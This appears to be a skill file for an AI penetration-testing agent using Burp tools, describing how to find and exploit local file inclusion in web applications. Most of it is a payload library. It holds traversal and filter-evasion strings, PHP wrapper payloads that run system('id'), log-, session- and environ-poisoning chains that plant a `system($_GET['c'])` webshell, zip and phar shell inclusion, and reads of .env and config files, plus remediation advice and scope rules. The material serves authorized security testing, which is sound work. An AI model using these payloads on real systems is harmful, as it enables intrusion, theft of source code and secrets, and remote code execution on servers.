---
skill: local-file-inclusion
name: Local File Inclusion (LFI) Testing
version: 1.0.0
category: file
severity: critical
owasp: [A03:2021, A01:2021]
cwe: [CWE-98, CWE-22, CWE-829]
tags: [vapt, file, lfi, include, rce]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions, url_encode]
inputs: [target, endpoints_with_include, test_user]
outputs: [findings.json, poc/, evidence/]
---

# Local File Inclusion (LFI)

## Purpose
Detect local file inclusion — where user input is passed to a
server-side `include` / `require` / `import` mechanism. LFI is more
dangerous than plain traversal because the included file is
*executed* as code, enabling RCE via log poisoning, upload + include,
or `php://filter` / `data://` wrappers.

## When to Use
- URL param looks like a page/template name (`?page=`, `?view=`,
  `?template=`, `?lang=`).
- Endpoint processes files (render, include, eval).
- PHP / Python / Java / Node / Ruby stacks.
- Include may accept file paths, not just IDs.
- Response reflects file content OR executes it.

## Preconditions & Signals
- `?page=about` → loads `about.php` (or renders it).
- `?lang=en` → loads `lang_en.php`.
- `?template=home` → renders `home.tpl`.
- Response contains content of included file.
- Error reveals include path (`/var/www/html/pages/home.php`).
- `warning: include(...)`: PHP error.

## Agent Workflow
1. **Identify include-style params** — `page`, `view`, `template`,
   `include`, `file`, `doc`, `document`, `lang`, `language`,
   `load`, `section`, `content`, `module`, `action`.
2. **Baseline** — send `?page=about`; observe response (rendered
   content vs source).
3. **Traversal probe** — `?page=../../../etc/passwd` — read file.
4. **Determine LFI vs read** — if response shows `/etc/passwd`
   content → read. If response shows PHP errors or includes page →
   include.
5. **RCE escalation** — LFI + code execution if any of:
   - **Log poisoning**: inject code into access log via
     `User-Agent`, `Referer`, or path; include log file.
   - **Upload + include**: upload file (e.g., image with PHP payload),
     include it.
   - **`php://filter`**: `php://filter/convert.base64-encode/resource=index.php`
     — read PHP source.
   - **`php://input`** (PHP): `?page=php://input` with code in body.
   - **`data://` wrapper** (if `allow_url_include=On`):
     `?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCAnaWQnKTsgPz4=`
     → base64 of `<?php system('id'); ?>`.
   - **`expect://`** (rare):
     `?page=expect://id`
   - **`/proc/self/environ`**: poison with env vars via `User-Agent`.
   - **`/proc/self/fd/N`**: read file descriptors.
   - **`/proc/self/cmdline`**: command line.
   - **Session file poisoning**: poison PHP session file
     (`/var/lib/php/sessions/sess_<id>`) with `User-Agent`, then
     include.
   - **SSH key / `.bash_history`** — read.
6. **Confirm RCE** — execute `id`, capture output.
7. **Evidence** — request/response, output, callback.

## Payload Library

**Basic LFI**
```
?page=../../../../etc/passwd
?page=../../../../etc/hostname
?page=../../../../etc/hosts
?page=../../../../proc/self/environ
?page=../../../../proc/self/cmdline
?page=../../../../var/log/apache2/access.log
?page=../../../../var/log/nginx/access.log
```

**Windows LFI**
```
?page=..\..\..\..\Windows\win.ini
?page=..\..\..\..\Windows\System32\drivers\etc\hosts
```

**Filter evasion**
```
....//....//....//etc/passwd
..%2f..%2f..%2fetc/passwd
%2e%2e%2f%2e%2e%2fetc/passwd
..%252f..%252fetc/passwd
..%c0%af..%c0%afetc/passwd
..%ef%bc%8f..%ef%bc%8fetc/passwd
..;/..;/etc/passwd
```

**PHP `php://filter` (read source, not execute)**
```
?page=php://filter/convert.base64-encode/resource=index.php
?page=php://filter/convert.base64-encode/resource=/var/www/html/config.php
?page=php://filter/read=convert.base64-encode/resource=../config
?page=php://filter/convert.base64-encode/resource=../../../../etc/passwd
```
(Response is base64 of the raw source — decode to see PHP source.)

**PHP `php://filter` with chain (RCE — php_filter_chain_generator)**
```
?page=php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|...
```
(Use `php_filter_chain_generator` to build chains for arbitrary code.)

**PHP `php://input`**
```http
POST /page.php?page=php://input HTTP/1.1
Content-Type: application/x-www-form-urlencoded

<?php system('id'); ?>
```
(Requires `allow_url_include=On`.)

**PHP `data://` wrapper**
```
?page=data://text/plain,<?php system('id'); ?>
?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==
```
(`PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==` = base64 of `<?php system('id'); ?>`.)
(Requires `allow_url_include=On`.)

**PHP `expect://` wrapper**
```
?page=expect://id
```

**PHP `zip://` wrapper**
```
?page=zip:///tmp/upload.zip%23shell.php
```
(Needs uploaded zip with shell inside.)

**PHP `phar://` wrapper**
```
?page=phar:///tmp/upload.phar/shell.php
```
(Needs uploaded phar archive.)

**PHP `zip://` combined with upload**
```
1. Upload evil.zip (contains shell.php) via avatar upload.
2. ?page=zip://uploads/evil.zip%23shell.php
3. Shell executes.
```

**Log poisoning — Apache access log**
```
1. Send request with payload in User-Agent:
   GET / HTTP/1.1
   User-Agent: <?php system($_GET['c']); ?>
2. Include log:
   ?page=../../../../var/log/apache2/access.log&c=id
3. Code executes.
```

**Log poisoning — Nginx access log**
```
1. Payload in User-Agent (or query in path).
2. ?page=../../../../var/log/nginx/access.log&c=id
```

**Log poisoning — SSH auth log**
```
1. SSH attempt with username `<?php system($_GET['c']); ?>`.
2. ?page=../../../../var/log/auth.log&c=id
```

**`/proc/self/environ` poisoning**
```
1. Send request with payload in User-Agent (env var HTTP_USER_AGENT).
2. ?page=../../../../proc/self/environ&c=id
3. Code executes.
```

**Session file poisoning (PHP)**
```
1. Payload stored in session (e.g., set via another endpoint that
   writes to session, like upload filename or profile field).
2. Session file: /var/lib/php/sessions/sess_<PHPSESSID>
3. ?page=../../../../var/lib/php/sessions/sess_<PHPSESSID>&c=id
```

**`/proc/self/fd/N` (Linux)**
```
?page=../../../../proc/self/fd/5
?page=../../../../proc/self/fd/6
?page=../../../../proc/self/fd/7
?page=../../../../proc/self/fd/8
?page=../../../../proc/self/fd/9
```
(File descriptors of open files — try each.)

**`/proc/self/maps` — memory map**
```
?page=../../../../proc/self/maps
```

**Python `os.path` fallback (Flask, Django)**
```
?page=../../../../etc/passwd
?page=../../../../app/main.py
?page=../../../../app/config.py
```

**Node / Express `fs.readFile`**
```
?page=../../../../etc/passwd
?page=../../../../app/index.js
```

**Java `FileInputStream`**
```
?page=../../../../etc/passwd
?page=../../../../WEB-INF/web.xml
?page=../../../../WEB-INF/classes/application.properties
```

**Java — read `WEB-INF/web.xml`**
```
?page=../../WEB-INF/web.xml
?page=../../WEB-INF/classes/application.properties
?page=../../WEB-INF/classes/application.yml
?page=../../META-INF/MANIFEST.MF
```

**Multibyte / Unicode bypass**
```
?page=..%c0%af..%c0%afetc/passwd
?page=..%e0%80%af..%e0%80%afetc/passwd
?page=%uff0e%uff0e%u2215etc/passwd
```

**Null byte truncation**
```
?page=../../../../etc/passwd%00
?page=../../../../etc/passwd%00.php
?page=../../../../etc/passwd\x00
?page=../../../../etc/passwd%2500
```

**Path truncation via length**
```
?page=../../../../../../../../../../../../etc/passwd%00
```

**Windows `php://filter` (rare)**
```
?page=php://filter/convert.base64-encode/resource=C:/inetpub/wwwroot/web.config
```

**Wrappers list (to test)**
```
php://filter
php://input
php://stdin
data://text/plain,...
data://text/plain;base64,...
expect://id
zip:///tmp/file.zip%23file
phar:///tmp/file.phar/file.php
file:///etc/passwd
http://COLLAB/x (RFI — cross-ref 82)
ftp://COLLAB/x
```

**LFI → RCE via PHP session poisoning (full chain)**
```
1. Get session ID from cookie (PHPSESSID=xyz).
2. Set a session value that contains PHP code:
   - Via a profile field: bio = "<?php system('id'); ?>"
   - Or via an "upload" that stores filename in session.
3. Include: ?page=../../../../var/lib/php/sessions/sess_xyz
4. Code executes.
```

**LFI → RCE via `/proc/self/environ` (full chain)**
```
1. Send: GET / HTTP/1.1 with User-Agent: <?php system('id'); ?>
2. Include: ?page=../../../../proc/self/environ
3. Code executes if environ contains payload.
```

**LFI → RCE via log file (full chain)**
```
1. Send: GET /?x=<?php system('id'); ?> (path logged)
2. Include: ?page=../../../../var/log/apache2/access.log
3. Or: `?page=../../../../var/log/nginx/access.log`
```

**LFI → source read via php://filter (no RCE)**
```
?page=php://filter/convert.base64-encode/resource=index.php
```

**LFI → source read via php://filter (multiple files)**
```
?page=php://filter/convert.base64-encode/resource=config.php
?page=php://filter/convert.base64-encode/resource=app/db.php
?page=php://filter/convert.base64-encode/resource=.env
?page=php://filter/convert.base64-encode/resource=../.env
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| File content returned (passwd, win.ini) | LFI confirmed (read) |
| PHP `include` error with our path | LFI confirmed |
| `php://filter` returns base64 of PHP source | LFI confirmed (source read) |
| `id` output in response | RCE confirmed |
| OOB callback | Blind RCE confirmed |
| Included file executes | RCE confirmed |

## False Positives
- Response is 404 page (not LFI).
- Response escapes file content (rare).
- WAF blocks payload.
- `php://filter` not available (disabled).
- `allow_url_include=Off` (blocks data://, php://input).
- Include validates against allowlist (blocked).

## Burp MCP Hooks
- `get_proxy_history` for include-style endpoints.
- `send_http1_request` for each payload.
- `set_active_editor_contents` for Repeater (raw bodies for
  `php://input`, `data://`).
- `send_burp_collaborator` for OOB (via `data://` with callback,
  `php://filter` chains, etc.).
- `get_burp_collaborator_interactions` to confirm OOB.
- `url_encode` for encoding.

## Reporting
Endpoint, param, technique (traversal / wrapper / log poison /
session poison), payload, proof (file content / RCE output / source
code), impact (source disclosure / RCE), CVSS.

## Remediation
- Allowlist filenames (`?page=about` → allowed `['about','home']`).
- Reject `..`, `/`, `\`, `%2e`, `%2f`, `%5c`, `%00`.
- Never pass user input to `include`/`require`.
- Disable `allow_url_include` and `allow_url_fopen` (PHP).
- Use whitelist-based router.
- Include files from a fixed base dir only.
- Disable PHP wrappers if not needed (or use `open_basedir`).
- Log poisoning: encode user-controlled fields in logs.
- Run with `open_basedir` / AppArmor / SELinux.
- Sanitise session file content.
- Do not store user-supplied code in session.
- Files from include path must be trusted.
- Update PHP / framework.

## Safety & Rules
- Authorized scope only.
- Use test account.
- Read only canary (`/etc/passwd`); do not read secrets.
- Use harmless RCE proof (`id`, `whoami`, `hostname`).
- Do not execute destructive commands.
- Do not leave poisoned log entries / sessions.
- Log every request.

## References
- OWASP: "File Inclusion"
- CWE-98 / CWE-22 / CWE-829
- PortSwigger: "LFI"
- `php_filter_chain_generator` (synacktiv)
- PHP wrappers documentation

## Card

```markdown
---
skill: local-file-inclusion
card: true
full: full/81-local-file-inclusion.md
severity: critical
---
# Local File Inclusion — Card

## Purpose
Include local files (execute) — higher impact than plain traversal.

## Load when
- `?page=`, `?view=`, `?template=`, `?lang=`, `?include=`
- PHP / Python / Java include-style endpoints

## Signals
- `?page=about` renders `about.php`
- `include` error reveals path
- Response shows file content vs source

## Top payloads
| Goal | Payload |
|---|---|
| Read file | `../../../../etc/passwd` |
| Read source | `php://filter/convert.base64-encode/resource=index.php` |
| RCE data | `data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==` |
| RCE php://input | `php://input` + POST body with `<?php system('id'); ?>` |
| Log poison | `../../../../var/log/apache2/access.log` after UA poison |
| /proc/self/environ | `../../../../proc/self/environ` |
| RCE expect | `expect://id` |
| RCE zip wrapper | `zip:///tmp/evil.zip%23shell.php` |

## MCP tools
`send_http1_request`, `set_active_editor_contents` (raw bodies),
`send_burp_collaborator` (OOB RCE proof).

## Confirmed when
- `/etc/passwd` returned → LFI (read)
- `php://filter` returns source → source read
- `id` output → RCE

## Load full skill for
- Full wrapper list
- Log / session / fd poisoning chains
- `php_filter_chain_generator` RCE
- Windows LFI

## Cross-refs
- Directory traversal → `80` · RFI → `82`
- Arbitrary read → `83` · write → `84`
```